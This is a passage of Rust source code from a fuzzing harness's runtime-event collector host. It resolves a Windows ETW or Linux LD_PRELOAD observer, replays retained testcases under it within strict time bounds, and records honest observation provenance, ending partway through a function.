// SPDX-License-Identifier: Apache-2.0

//! Host harness for the platform-neutral runtime-event collector (#60).
//!
//! A *collector* observes the process, filesystem, and module-load effects a
//! target performs while a testcase runs — including effects a target performs on
//! a **clean exit** (no crash) — and emits the versioned `bhf.collector-event.v1`
//! JSONL contract (see the `runtime_collector` crate). This module resolves the
//! `--collector` spec, runs the resolved provider for a testcase, attributes the
//! observed events to the testcase's descendant process tree, and feeds them
//! through the SAME bug-oracle registry the LD_PRELOAD runtime oracles (#59) use,
//! so a clean-exit semantic violation becomes a `binary_semantic` finding. The
//! raw [`CollectorSession`] evidence is stored next to the finding so replay can
//! reproduce it deterministically and a reviewer can audit the attribution.
//!
//! Providers are decoupled from this host by the JSONL wire format: a native
//! Windows ETW provider, an out-of-tree sidecar, or the dependency-free mock all
//! satisfy the same contract. `--collector auto` resolves to the native
//! `bhf-collector-win` ETW sidecar on Windows and to the in-process LD_PRELOAD
//! runtrace adapter on Linux (the `runtrace → collector` seam in
//! `crate::auto::runtrace`), so a clean-exit semantic violation becomes a
//! `binary_semantic` finding on either platform. Where no built-in provider
//! exists (no shim on a non-Windows host), `auto` stays inactive rather than
//! fabricating a clean observation; an external provider is always available
//! through `--collector <PATH>`.

use anyhow::{anyhow, Context};
use finding_rules::oracle_registry::ORACLE_REGISTRY;
use finding_rules::oracle_sdk::OracleHit;
use runtime_collector::{
    attribute, BackendInfo, CollectorProvenance, CollectorSession, CollectorSessionSet,
};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::{Duration, Instant};

/// The default bounded post-exit observation window, in milliseconds.
pub const DEFAULT_WINDOW_MS: u64 = 250;

/// How long the host waits for a sidecar to signal it is live and watching (the
/// readiness ack) before giving up and recording a degraded, not-observed run. A
/// sidecar that never readies is bounded by this timeout rather than blocking the
/// run or being mistaken for a clean observation.
pub const READINESS_TIMEOUT: Duration = Duration::from_secs(5);

/// Upper bound on how long the replayed target itself may run under the observer
/// before it is killed (the replay is a single bounded execution, not a campaign).
pub const REPLAY_TARGET_TIMEOUT: Duration = Duration::from_secs(30);

/// Upper bound on how long the host waits for the observer to finish writing its
/// sink after the replay completes. A provider that readies then wedges is killed
/// at this bound and recorded not-observed, so it can never hang the fuzz command
/// despite `--collector-window-ms` (#76 P2).
pub const CAPTURE_DRAIN: Duration = Duration::from_secs(3);

/// How the collector observed this run, recorded in provenance so a reviewer never
/// reads a limited observation as whole-campaign coverage (#76).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ObservationMode {
    /// A specific retained testcase replayed under the collector. Coverage is
    /// limited to that one replayed execution — NOT the whole campaign.
    Replay,
    /// The Linux runtrace built-in re-expressing the campaign's aggregate shim log
    /// as collector events. Coverage is campaign-level/aggregate, not a per-testcase
    /// replay, so per-case identity is never fabricated for it.
    Aggregate,
}

impl ObservationMode {
    /// Short provenance label.
    pub fn label(self) -> &'static str {
        match self {
            ObservationMode::Replay => "replay",
            ObservationMode::Aggregate => "aggregate",
        }
    }

    /// The coverage scope this observation honestly represents.
    pub fn coverage(self) -> &'static str {
        match self {
            ObservationMode::Replay => "single-testcase-replay",
            ObservationMode::Aggregate => "whole-campaign-aggregate",
        }
    }

    /// Stamp `observation`/`coverage` onto a run-provenance JSON object, so the run
    /// manifest states which (limited) scope was observed.
    pub fn stamp(self, provenance: &mut Value) {
        if let Some(obj) = provenance.as_object_mut() {
            obj.insert("observation".to_owned(), json!(self.label()));
            obj.insert("coverage".to_owned(), json!(self.coverage()));
        }
    }
}

/// Event classes the Linux built-in (runtrace→collector) provider can observe at
/// all — its *declared* coverage (AC7), independent of what fires on any one run.
/// This is exactly the set [`crate::auto::runtrace::to_collector_event`] can
/// produce from the LD_PRELOAD shim's event vocabulary. The shim cannot observe
/// `shell_execute`/`registry`, nor the create/write/rename file sub-kinds, so
/// declaring those would overstate coverage and mislead a blind-spot audit.
pub const RUNTRACE_SUPPORTED_CLASSES: &[&str] = &[
    "file_delete",
    "file_open",
    "module_load",
    "network",
    "process_create",
];

/// Event classes the native Windows ETW provider (`bhf-collector-win`) can
/// observe — the process, file-I/O, and image-load kernel providers it
/// subscribes to. It does not subscribe to a network or registry provider, so
/// those are deliberately absent.
pub const WINDOWS_SUPPORTED_CLASSES: &[&str] = &[
    "file_create",
    "file_delete",
    "file_open",
    "file_rename",
    "file_write",
    "module_load",
    "process_create",
    "shell_execute",
];

/// How `--collector` resolves a provider.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub enum CollectorSpec {
    /// No collector (default): behaviour is unchanged (crash-only / #59 oracles).
    #[default]
    Off,
    /// The built-in provider for this platform (Windows ETW; inactive elsewhere).
    Auto,
    /// An external sidecar executable that speaks the collector JSONL protocol.
    Sidecar(PathBuf),
}

/// clap value parser for `--collector <auto|none|PATH>`.
pub fn parse_collector_spec(value: &str) -> Result<CollectorSpec, String> {
    match value {
        "none" | "off" => Ok(CollectorSpec::Off),
        "auto" => Ok(CollectorSpec::Auto),
        path if !path.is_empty() => Ok(CollectorSpec::Sidecar(PathBuf::from(path))),
        _ => Err("expected `auto`, `none`, or a path to a collector sidecar".to_owned()),
    }
}

/// How a resolved collector actually observes a testcase.
#[derive(Debug, Clone)]
enum CollectorSource {
    /// An external sidecar executable spawned per observation (Windows ETW
    /// `bhf-collector-win`, or any `--collector <PATH>` provider).
    Sidecar(PathBuf),
    /// The Linux built-in provider: the LD_PRELOAD runtrace shim. The host runs
    /// the target under this shim and feeds the captured events to the collector
    /// through the `runtrace → collector` adapter, so `--collector auto` works on
    /// Linux without a native sidecar. Carries the resolved shim so the host can
    /// arm a target execution with it.
    Runtrace(crate::runtime_oracles::RuntimeOracles),
}

/// A resolved, runnable collector provider.
#[derive(Debug, Clone)]
pub struct ResolvedCollector {
    source: CollectorSource,
    window_ms: u64,
    backend: BackendInfo,
}

/// Locate the native Windows collector sidecar next to the running `bhf`
/// executable, honoring the `BHF_COLLECTOR_WIN` override first. Only consulted on
/// Windows (see [`resolve_auto`]): on a non-Windows host the built-in provider is
/// the runtrace adapter, and a Linux-built `bhf-collector-win` cannot observe
/// anyway (it exits non-zero), so `auto` never selects it there — an explicit
/// `--collector <PATH>` is the escape hatch for a custom non-Windows sidecar.
fn locate_windows_sidecar() -> Option<PathBuf> {
    if let Some(explicit) = std::env::var_os("BHF_COLLECTOR_WIN") {
        let p = PathBuf::from(explicit);
        if p.is_file() {
            return Some(p);
        }
    }
    let exe = std::env::current_exe().ok()?;
    let dir = exe.parent()?;
    for name in ["bhf-collector-win", "bhf-collector-win.exe"] {
        let candidate = dir.join(name);
        if candidate.is_file() {
            return Some(candidate);
        }
    }
    None
}

/// Resolve `spec` into a runnable provider, or `None` when the collector is off
/// or no built-in provider exists for this platform.
///
/// `auto` resolves to the native `bhf-collector-win` ETW sidecar on Windows and
/// to the in-process LD_PRELOAD runtrace adapter on Linux (the built-in provider
/// for each platform). On a non-Windows host where the runtrace shim is
/// unavailable it stays inactive (no fabricated clean run); an explicit
/// `--collector <PATH>` sidecar is always available and hard-errors if the path
/// is not an executable file.
pub fn resolve(spec: &CollectorSpec, window_ms: u64) -> anyhow::Result<Option<ResolvedCollector>> {
    match spec {
        CollectorSpec::Off => Ok(None),
        CollectorSpec::Auto => resolve_auto(window_ms),
        CollectorSpec::Sidecar(path) => {
            if !path.is_file() {
                return Err(anyhow!(
                    "--collector {}: not an executable file",
                    path.display()
                ));
            }
            Ok(Some(resolved_for(path.clone(), window_ms)?))
        }
    }
}

/// Resolve `--collector auto` to the built-in provider for this platform: the
/// native Windows ETW sidecar on Windows, the LD_PRELOAD runtrace adapter on a
/// non-Windows host (inactive when its shim is unavailable). The `cfg!(windows)`
/// branch keeps both paths compiled on every platform (so neither helper is
/// platform-dead) while selecting the right one at runtime.
fn resolve_auto(window_ms: u64) -> anyhow::Result<Option<ResolvedCollector>> {
    if cfg!(windows) {
        match locate_windows_sidecar() {
            // The auto-resolved Windows sidecar is the known native ETW provider,
            // so it declares the ETW-observable classes (AC7). An arbitrary
            // `--collector <PATH>` sidecar cannot be assumed to, and declares none.
            Some(path) => {
                let mut resolved = resolved_for(path, window_ms)?;
                resolved.backend = resolved
                    .backend
                    .with_supported_classes(WINDOWS_SUPPORTED_CLASSES.iter().copied());
                Ok(Some(resolved))
            }
            None => Err(anyhow!(
                "--collector auto: the native Windows collector (bhf-collector-win) \
                 was not found next to bhf; build it (`cargo build -p bhf_collector_win`) \
                 or set BHF_COLLECTOR_WIN to its path"
            )),
        }
    } else {
        match crate::runtime_oracles::RuntimeOracles::resolve(
            crate::runtime_oracles::RuntimeOracleMode::Auto,
            "reporting",
        )? {
            Some(shim) => Ok(Some(resolved_runtrace(shim, window_ms))),
            // No runtrace shim on this host: stay inactive rather than fabricate a
            // clean run.
            None => Ok(None),
        }
    }
}

fn resolved_for(sidecar: PathBuf, window_ms: u64) -> anyhow::Result<ResolvedCollector> {
    let bytes = std::fs::read(&sidecar)
        .with_context(|| format!("read collector sidecar {}", sidecar.display()))?;
    let name = sidecar
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or("sidecar")
        .to_owned();
    let backend = BackendInfo::new(name, "sidecar", corpus::hex_lower(&Sha256::digest(&bytes)));
    Ok(ResolvedCollector {
        source: CollectorSource::Sidecar(sidecar),
        window_ms,
        backend,
    })
}

/// Build the Linux built-in (runtrace-backed) collector. The backend hash is the
/// shim's own SHA-256, so a collector finding audits back to the exact shim.
fn resolved_runtrace(
    shim: crate::runtime_oracles::RuntimeOracles,
    window_ms: u64,
) -> ResolvedCollector {
    let backend = BackendInfo::new(
        "runtrace",
        env!("CARGO_PKG_VERSION"),
        shim.shim_sha256().to_owned(),
    )
    .with_supported_classes(RUNTRACE_SUPPORTED_CLASSES.iter().copied());
    ResolvedCollector {
        source: CollectorSource::Runtrace(shim),
        window_ms,
        backend,
    }
}

/// What a lane hands the collector for one observation.
pub struct CollectorRunParams<'a> {
    pub testcase: String,
    pub worker: u32,
    pub root: String,
    pub root_image: String,
    pub input: &'a [u8],
    pub tmp_dir: PathBuf,
    /// Launches the retained target to replay, UNDER the already-ready observer,
    /// and returns the spawned child. The host calls this only AFTER the sidecar
    /// has acked readiness, so the observer is watching when the target runs, and
    /// records the child's real PID. `None` means there is no target to launch on
    /// this host (for example the sidecar path with no wired launch): the run is
    /// then recorded `not_observed`, never claimed as a replay that did not run
    /// (#76). The observer is still spawned and supervised so a readiness-but-hang
    /// provider is bounded rather than hanging the command.
    pub launch: Option<ReplayLauncher<'a>>,
}

/// Spawns the retained replay target and returns it [`LaunchedReplay`]. Called by
/// the host after the readiness ack. The launcher returns IMMEDIATELY: any stdin
/// input is delivered on a background thread, so a target that does not drain
/// stdin cannot block the supervising thread before its bounded wait begins (#76
/// re-review).
pub type ReplayLauncher<'a> = Box<dyn Fn() -> anyhow::Result<LaunchedReplay> + 'a>;

/// A launched replay target plus its background stdin-delivery thread (if any).
pub struct LaunchedReplay {
    /// The running target. The supervisor bounded-waits and reaps it.
    pub child: std::process::Child,
    /// Joins the thread writing the retained input to the target's stdin, so the
    /// supervisor can reap it after the target exits or is killed (the closed pipe
    /// unblocks any pending write). `None` for non-stdin input modes. A benign
    /// `BrokenPipe` here is expected when the target finishes (crashes/exits)
    /// before draining all input — that is the target's behavior, not a failure.
    pub delivery: Option<std::thread::JoinHandle<std::io::Result<()>>>,
}

/// What makes two collector hits one finding.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Dedupe {
    /// The oracle signature: rule, API and the subject (the path, command or
    /// address), for a replay of one testcase.
    BySignature,
    /// Rule, oracle and API, for a whole campaign, where every input's subject
    /// differs.
    BySite,
}

/// One collector-sourced semantic finding ready to be written.
#[derive(Debug, Clone)]
pub struct CollectorFinding {
    pub hit: OracleHit,
    pub signature: String,
    pub provenance: CollectorProvenance,
    pub root: String,
    pub attributing_event: Value,
    pub process_tree: Vec<u32>,
    pub session_jsonl: String,
}

/// The result of one collector observation: the deduplicated findings plus the
/// run-manifest provenance block.
pub struct CollectorOutcome {
    pub findings: Vec<CollectorFinding>,
    pub run_provenance: Value,
}

/// The outcome of spawning the sidecar, launching the target under it, and
/// draining the capture — all bounded.
enum ObserveOutcome {
    /// The observer acked readiness, the target was launched under it and ran, and
    /// the observer wrote a sink. Carries the raw JSONL and the launched target's
    /// real PID (so the caller can confirm the evidence is about THAT process).
    Observed { jsonl: String, replayed_pid: u32 },
    /// The run could not be observed as a replay (no readiness ack, no target to
    /// launch, the capture timed out, a failed capture, or no sink). Carries a
    /// degrade reason routed to [`ResolvedCollector::not_observed`] — never a clean
    /// assurance, and never a false replay claim.
    NotObserved(String),
}

/// A retained campaign testcase chosen to replay under the collector: real bytes,
/// a real testcase id, the worker that replays it, and the input's content hash —
/// never a synthetic `testcase:"fuzz"` / empty input (#76).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ReplayTestcase {
    pub testcase: String,
    pub worker: u32,
    pub input: Vec<u8>,
    /// SHA-256 of `input`, recorded in provenance so the replayed input is
    /// identifiable and the selection is auditable.
    pub input_sha256: String,
}

/// SHA-256 of `bytes` as lowercase hex.
fn sha256_hex(bytes: &[u8]) -> String {
    corpus::hex_lower(&Sha256::digest(bytes))
}

/// The most retained inputs a lane replays under the collector after a
/// campaign, one bounded, observed execution each (#246, #247).
pub const MAX_REPLAYS: usize = 16;

impl ReplayTestcase {
    /// A retained input named `testcase` (a finding id, `seed-0003`, an AFL++
    /// queue entry), replayed by worker 0.
    pub fn new(testcase: impl Into<String>, input: Vec<u8>) -> Self {
        let input_sha256 = sha256_hex(&input);
        Self {
            testcase: testcase.into(),
            worker: 0,
            input,
            input_sha256,
        }
    }
}

/// The inputs to replay: `candidates` in their order (the most interesting
/// first), each content once, at most [`MAX_REPLAYS`] of them, with how many
/// were left out.
pub fn bounded_replay_set(
    candidates: impl IntoIterator<Item = ReplayTestcase>,
) -> (Vec<ReplayTestcase>, usize) {
    let mut seen = BTreeSet::new();
    let mut kept = Vec::new();
    let mut dropped = 0;
    for candidate in candidates {
        if !seen.insert(candidate.input_sha256.clone()) {
            continue;
        }
        if kept.len() < MAX_REPLAYS {
            kept.push(candidate);
        } else {
            dropped += 1;
        }
    }
    (kept, dropped)
}

/// What a lane's replays observed together.
pub struct ReplaySetOutcome {
    /// One finding per rule, oracle and API, as the aggregate view keeps them,
    /// with the replayed input that produced it first: two replays that reach
    /// one sink with different subjects (the command a fuzzed `system()` ran)
    /// are one finding.
    pub findings: Vec<(CollectorFinding, ReplayTestcase)>,
    pub run_provenance: Value,
}

/// Merge the outcome of each replay into one run provenance. The run was
/// observed when any replay was; a clean assurance needs every replay observed
/// and clean, so one replay the observer missed cannot read as clean. Each
/// replay is listed with its input's hash, the launched PID when there was one,
/// and its findings; `replays_dropped` counts the retained inputs past
/// [`MAX_REPLAYS`].
pub fn merge_replays(
    replays: Vec<(ReplayTestcase, CollectorOutcome)>,
    dropped: usize,
) -> ReplaySetOutcome {
    let mut findings: Vec<(CollectorFinding, ReplayTestcase)> = Vec::new();
    let mut sites = BTreeSet::new();
    let mut listed = Vec::new();
    let mut tree_scope: BTreeSet<u64> = BTreeSet::new();
    let mut classes: BTreeSet<String> = BTreeSet::new();
    let mut unsupported: BTreeSet<String> = BTreeSet::new();
    let (mut lost, mut permission_denied) = (0u64, false);
    let mut observed_any = false;
    let mut clean_all = !replays.is_empty();
    let mut base: Option<Value> = None;
    for (replay, outcome) in replays {
        let provenance = outcome.run_provenance;
        let observed = provenance["observed"] == Value::Bool(true);
        observed_any |= observed;
        clean_all &= observed && provenance["clean_assurance"] == Value::Bool(true);
        let ints = |key: &str| {
            provenance[key]
                .as_array()
                .into_iter()
                .flatten()
                .filter_map(Value::as_u64)
                .collect::<Vec<_>>()
        };
        tree_scope.extend(ints("process_tree_scope"));
        let strings = |value: &Value| {
            value
                .as_array()
                .into_iter()
                .flatten()
                .filter_map(Value::as_str)
                .map(str::to_owned)
                .collect::<Vec<_>>()
        };
        classes.extend(strings(&provenance["observed_event_classes"]));
        let fidelity = &provenance["fidelity"];
        unsupported.extend(strings(&fidelity["unsupported_fields"]));
        lost += fidelity["lost"].as_u64().unwrap_or(0);
        permission_denied |= fidelity["permission_denied"] == Value::Bool(true);
        let mut entry = json!({
            "testcase": replay.testcase,
            "input_sha256": replay.input_sha256,
            "observed": observed,
            "findings": outcome.findings.len(),
        });
        if let Some(pid) = provenance.get("replayed_pid") {
            entry["replayed_pid"] = pid.clone();
        }
        if !observed {
            entry["reason"] = fidelity["unsupported_fields"].clone();
        }
        listed.push(entry);
        for finding in outcome.findings {
            let site = format!(
                "{}|{}|{}",
                finding.hit.rule_id, finding.hit.oracle_name, finding.hit.api
            );
            if sites.insert(site) {
                findings.push((finding, replay.clone()));
            }
        }
        if base.is_none() || (observed && base.as_ref().is_some_and(|b| b["observed"] != true)) {
            base = Some(provenance);
        }
    }
    let mut run_provenance = base.unwrap_or_else(|| json!({ "active": true }));
    if let Some(obj) = run_provenance.as_object_mut() {
        obj.remove("replayed_pid");
        obj.insert("observed".to_owned(), json!(observed_any));
        obj.insert("clean_assurance".to_owned(), json!(clean_all));
        obj.insert(
            "process_tree_scope".to_owned(),
            json!(tree_scope.into_iter().collect::<Vec<_>>()),
        );
        obj.insert(
            "observed_event_classes".to_owned(),
            json!(classes.into_iter().collect::<Vec<_>>()),
        );
        obj.insert(
            "fidelity".to_owned(),
            json!({
                "lost": lost,
                "permission_denied": permission_denied,
                "unsupported_fields": unsupported.into_iter().collect::<Vec<_>>(),
            }),
        );
        obj.insert("replays".to_owned(), Value::Array(listed));
        obj.insert("replays_dropped".to_owned(), json!(dropped));
    }
    ReplaySetOutcome {
        findings,
        run_provenance,
    }
}

/// Does this crash finding belong to `harness_id`'s campaign? A multi-target work
/// dir shares one `results/findings/` tree, so a replay must only adopt THIS
/// target's retained evidence — never another target's input/ID (#76 P2). The
/// association is read from the finding's recorded target identity.
fn finding_matches_harness(finding_dir: &Path, harness_id: &str) -> bool {
    let Ok(bytes) = std::fs::read(finding_dir.join("finding.json")) else {
        return false;
    };
    let Ok(doc) = serde_json::from_slice::<Value>(&bytes) else {
        return false;
    };
    // The identity a lane records for its target: the binary path (binary-fuzz) or
    // the harness id (harness lanes). Match any of the known locations exactly.
    for ptr in [
        "/target/binary/path",
        "/target/harness",
        "/harness_id",
        "/harness",
    ] {
        if doc.pointer(ptr).and_then(Value::as_str) == Some(harness_id) {
            return true;
        }
    }
    false
}

/// The retained testcases of `harness_id`'s campaign to replay under the
/// collector, the most interesting first: a crash finding's stored
/// `testcase.bin` **from this harness's campaign** by id, then its persisted
/// coverage-corpus inputs (already stored per-harness) by name (#246). Empty
/// when the campaign retained nothing to replay — the caller then records a
/// degraded, not-observed run rather than fabricating a synthetic
/// observation. Deterministic, so a replayed finding is reproducible, and each
/// input's hash is recorded.
///
/// Collector findings (`COL-` ids) are skipped: they are what this pass writes,
/// and are not themselves campaign testcases. Crash findings whose recorded target
/// does not match `harness_id` are skipped so a sibling target's input is never
/// adopted.
pub fn retained_replay_testcases(work_dir: &Path, harness_id: &str) -> Vec<ReplayTestcase> {
    let mut retained = Vec::new();
    // 1) This harness's crash findings: results/findings/<id>/testcase.bin.
    let findings_dir = corpus::layout::findings_dir(work_dir);
    if let Ok(entries) = std::fs::read_dir(&findings_dir) {
        let mut crash_ids: Vec<(String, PathBuf)> = entries
            .flatten()
            .filter_map(|e| {
                let name = e.file_name().to_str()?.to_owned();
                if name.starts_with("COL-") {
                    return None; // collector's own findings, not a campaign testcase
                }
                let dir = e.path();
                let tc = dir.join("testcase.bin");
                // Only this harness's findings — never a sibling target's input.
                (tc.is_file() && finding_matches_harness(&dir, harness_id)).then_some((name, tc))
            })
            .collect();
        crash_ids.sort();
        for (id, tc) in crash_ids {
            if let Ok(bytes) = std::fs::read(&tc) {
                retained.push(ReplayTestcase::new(id, bytes));
            }
        }
    }

    // 2) Persisted coverage corpus: corpus/<harness_id>/queue/<sha>.bin. This path
    //    is already scoped to the harness, so it cannot adopt a sibling's input.
    let queue = work_dir.join("corpus").join(harness_id).join("queue");
    if let Ok(entries) = std::fs::read_dir(&queue) {
        let mut inputs: Vec<(String, PathBuf)> = entries
            .flatten()
            .filter_map(|e| {
                let p = e.path();
                let stem = p.file_stem()?.to_str()?.to_owned();
                (p.extension().and_then(|x| x.to_str()) == Some("bin")).then_some((stem, p))
            })
            .collect();
        inputs.sort();
        for (stem, path) in inputs {
            if let Ok(bytes) = std::fs::read(&path) {
                retained.push(ReplayTestcase::new(format!("corpus-{stem}"), bytes));
            }
        }
    }
    retained
}

/// Wait for `child` to exit, but no later than `deadline`. Returns its exit
/// status if it exited in time, or `None` after killing and reaping it on
/// timeout. Guarantees a bounded wait (no unbounded `child.wait()`).
pub(crate) fn wait_child_until(
    child: &mut std::process::Child,
    deadline: Instant,
) -> Option<std::process::ExitStatus> {
    let left = deadline.saturating_duration_since(Instant::now());
    let status = replay_min::process::wait_exit_within(child, left)
        .ok()
        .flatten();
    if status.is_none() {
        let _ = child.kill();
        let _ = child.wait();
    }
    status
}

impl ResolvedCollector {
    fn backend(&self) -> &BackendInfo {
        &self.backend
    }

    /// The run-manifest `mode` label for this provider's source.
    fn source_label(&self) -> &'static str {
        match &self.source {
            CollectorSource::Sidecar(_) => "sidecar",
            CollectorSource::Runtrace(_) => "runtrace",
        }
    }

    /// The resolved runtrace shim when this is the Linux built-in provider, else
    /// `None` (a sidecar provider). The host uses it to arm a target execution so
    /// the collector can observe the run's effects through the shim.
    pub fn runtrace_shim(&self) -> Option<&crate::runtime_oracles::RuntimeOracles> {
        match &self.source {
            CollectorSource::Runtrace(shim) => Some(shim),
            CollectorSource::Sidecar(_) => None,
        }
    }

    /// Evaluate a raw `bhf.collector-event.v1` JSONL stream (for example the one
    /// the `runtrace → collector` adapter produced from a run's shim events) and
    /// return the deduplicated findings plus run provenance — the same evaluation
    /// the sidecar path performs on the sink it reads.
    pub fn evaluate_jsonl(&self, jsonl: &str, root: &str) -> CollectorOutcome {
        let set = CollectorSessionSet::from_jsonl(jsonl);
        self.evaluate(&set, root)
    }

    /// [`Self::evaluate_jsonl`] for a whole campaign's events (the Linux
    /// runtrace view of `bhf fuzz`): one finding per rule, oracle and API, as
    /// the oracle lane keeps them, since each input's subject (the command a
    /// fuzzed `system()` ran) differs; and none for a rule in `skip_rules`, the
    /// ones the oracle lane already wrote with their own testcases.
    pub fn evaluate_aggregate_jsonl(
        &self,
        jsonl: &str,
        root: &str,
        skip_rules: &BTreeSet<String>,
    ) -> CollectorOutcome {
        let set = CollectorSessionSet::from_jsonl(jsonl);
        self.evaluate_with(&set, root, Dedupe::BySite, skip_rules)
    }

    /// Spawn the sidecar, LAUNCH the retained target under it once it is ready,
    /// observe through the target's exit plus the post-exit window, and return the
    /// sink — all bounded. This is the honest replay: a real target process runs,
    /// under the ready observer, with its real PID handed to the observer; the
    /// result carries that PID so the caller can confirm the evidence is about it.
    ///
    /// Any failure to genuinely replay-and-observe — no readiness ack, no target to
    /// launch, the capture timing out, a failed capture, or a sink with no session
    /// — routes to [`ObserveOutcome::NotObserved`], never a false replay claim.
    fn observe(&self, params: &CollectorRunParams<'_>) -> anyhow::Result<ObserveOutcome> {
        let sidecar = match &self.source {
            CollectorSource::Sidecar(path) => path,
            CollectorSource::Runtrace(_) => {
                return Err(anyhow!(
                    "the runtrace-backed collector is driven by the host (it observes the \
                     target under the LD_PRELOAD shim), not spawned as a sidecar"
                ));
            }
        };

        // No retained target to launch under the observer on this host: do not
        // spawn an observer that watches nothing, and never claim a replay that did
        // not run. The caller records a degraded, not-observed run.
        let Some(launch) = params.launch.as_ref() else {
            return Ok(ObserveOutcome::NotObserved("no_replay_target".to_owned()));
        };

        std::fs::create_dir_all(&params.tmp_dir)
            .with_context(|| format!("create {}", params.tmp_dir.display()))?;
        let sink = params.tmp_dir.join("collector.jsonl");
        let input_path = params.tmp_dir.join("collector_input.bin");
        let ready_path = params.tmp_dir.join("collector.ready");
        let pid_path = params.tmp_dir.join("collector.target_pid");
        let done_path = params.tmp_dir.join("collector.done");
        std::fs::write(&input_path, params.input)
            .with_context(|| format!("write {}", input_path.display()))?;
        // Clear prior sink / handshake markers so a stale one is never mistaken for
        // this run's.
        for stale in [&sink, &ready_path, &pid_path, &done_path] {
            let _ = std::fs::remove_file(stale);
        }

        let mut child = Command::new(sidecar)
            .env("BHF_COLLECTOR_TESTCASE", &params.testcase)
            .env("BHF_COLLECTOR_WORKER", params.worker.to_string())
            .env("BHF_COLLECTOR_ROOT", &params.root)
            .env("BHF_COLLECTOR_ROOT_IMAGE", &params.root_image)
            .env("BHF_COLLECTOR_WINDOW_MS", self.window_ms.to_string())
            .env("BHF_COLLECTOR_INPUT", &input_path)
            .env("BHF_COLLECTOR_LOG", &sink)
            .env("BHF_COLLECTOR_READY", &ready_path)
            .env("BHF_COLLECTOR_TARGET_PID", &pid_path)
            .env("BHF_COLLECTOR_DONE", &done_path)
            .spawn()
            .with_context(|| format!("spawn collector sidecar {}", sidecar.display()))?;

        // 1. Wait for the readiness ack, the child exiting first, or the timeout.
        let ready_deadline = Instant::now() + READINESS_TIMEOUT;
        let mut readied = false;
        let mut exited_before_ready = false;
        while Instant::now() < ready_deadline {
            if ready_path.exists() {
                readied = true;
                break;
            }
            match child.try_wait() {
                Ok(Some(_status)) => {
                    exited_before_ready = true;
                    break;
                }
                Ok(None) => {}
                Err(error) => {
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err(anyhow!("collector sidecar {}: {error}", sidecar.display()));
                }
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        if !readied {
            if !exited_before_ready {
                let _ = child.kill();
            }
            let _ = child.wait();
            let reason = if exited_before_ready {
                "collector_exited_before_ready"
            } else {
                "collector_no_readiness_ack"
            };
            return Ok(ObserveOutcome::NotObserved(reason.to_owned()));
        }

        // 2. Launch the retained target UNDER the ready observer, record its PID.
        //    The launcher returns IMMEDIATELY (stdin is delivered on a background
        //    thread), so the whole launch/delivery/wait lifecycle below runs under
        //    the bounded deadline rather than blocking on an unbounded stdin write
        //    that a target which never drains stdin could stall forever (#76).
        let launched = match (launch)() {
            Ok(launched) => launched,
            Err(error) => {
                // Killing the sidecar PROCESS never stops an ETW session it owns
                // (that is the sidecar's own teardown) — we only ever kill it, we
                // never issue a control STOP on a session we do not own (#77).
                let _ = child.kill();
                let _ = child.wait();
                return Err(error.context("launch the replay target under the collector"));
            }
        };
        let mut target = launched.child;
        let delivery = launched.delivery;
        let replayed_pid = target.id();

        // 3. Hand the real PID to the observer so it attributes to our launched
        //    process (a system-wide tracer may instead observe the PID directly).
        let _ = std::fs::write(&pid_path, replayed_pid.to_string());

        // 4. Bounded-wait the target. A target that does NOT exit within the bound —
        //    e.g. one that never drains the delivered input and hangs — is killed
        //    and reaped here; the sidecar is reaped too, and the run degrades to
        //    not-observed rather than being attributed an incompletely-delivered
        //    replay. Then reap the stdin-delivery thread (the target's exit/kill
        //    closed the pipe, so a pending write unblocks).
        let target_status = wait_child_until(&mut target, Instant::now() + REPLAY_TARGET_TIMEOUT);
        if let Some(handle) = delivery {
            let _ = handle.join();
        }
        if target_status.is_none() {
            let _ = child.kill();
            let _ = child.wait();
            return Ok(ObserveOutcome::NotObserved(
                "collector_replay_target_timeout".to_owned(),
            ));
        }

        // Hold for the post-exit observation window.
        let window_end = Instant::now() + Duration::from_millis(self.window_ms);
        while Instant::now() < window_end {
            std::thread::sleep(Duration::from_millis(10));
        }

        // 5. Tell the observer the replay completed so it can stop and emit.
        let _ = std::fs::write(&done_path, b"done");

        // 6. Bounded-wait the observer to finish writing its sink (#76 P2): a
        //    provider that readies then wedges is killed here, never hangs the run.
        let Some(status) = wait_child_until(&mut child, Instant::now() + CAPTURE_DRAIN) else {
            return Ok(ObserveOutcome::NotObserved(
                "collector_capture_timeout".to_owned(),
            ));
        };
        if !status.success() {
            return Ok(ObserveOutcome::NotObserved(format!(
                "collector_capture_failed_exit_{}",
                status
                    .code()
                    .map(|c| c.to_string())
                    .unwrap_or_else(|| "signal".to_owned())
            )));
        }

        // 7. Read the sink the observer wrote.
        match std::fs::read_to_string(&sink) {
            Ok(jsonl) => Ok(ObserveOutcome::Observed {
                jsonl,
                replayed_pid,
            }),
            Err(_) => Ok(ObserveOutcome::NotObserved(
                "collector_sink_missing".to_owned(),
            )),
        }
    }

    /// Replay a retained testcase under the collector, attribute the events, and
    /// evaluate the oracle registry over them, returning deduplicated findings plus
    /// run provenance.
    ///
    /// A run that was not genuinely replayed-and-observed (no readiness ack, no
    /// target to launch, a timed-out/failed capture, a sink with no session for the
    /// replayed testcase/worker, or evidence NOT rooted at the launched PID) yields
    /// the degraded [`Self::not_observed`] contract — never a clean assurance, and
    /// never a replay claim for a target that did not actually run (#76).
    pub fn run_once(&self, params: &CollectorRunParams<'_>) -> anyhow::Result<CollectorOutcome> {
        match self.observe(params)? {
            ObserveOutcome::NotObserved(reason) => Ok(self.not_observed(reason)),
            ObserveOutcome::Observed {
                jsonl,
                replayed_pid,
            } => {
                let set = CollectorSessionSet::from_jsonl(&jsonl);
                let Some(session) = set.session(&params.testcase, params.worker) else {
                    // The observer produced no session for the replayed
                    // testcase/worker: nothing honest to evaluate.
                    return Ok(self.not_observed("testcase_not_observed"));
                };
                // Honesty invariant: the evidence must be about the process we
                // actually launched. If the observer's session is not rooted at the
                // replayed PID, it did not observe our target — degrade rather than
                // claim a replay of it.
                if session.root_pid() != Some(replayed_pid) {
                    return Ok(self.not_observed("replayed_process_not_observed"));
                }
                let mut outcome = self.evaluate(&set, &params.root);
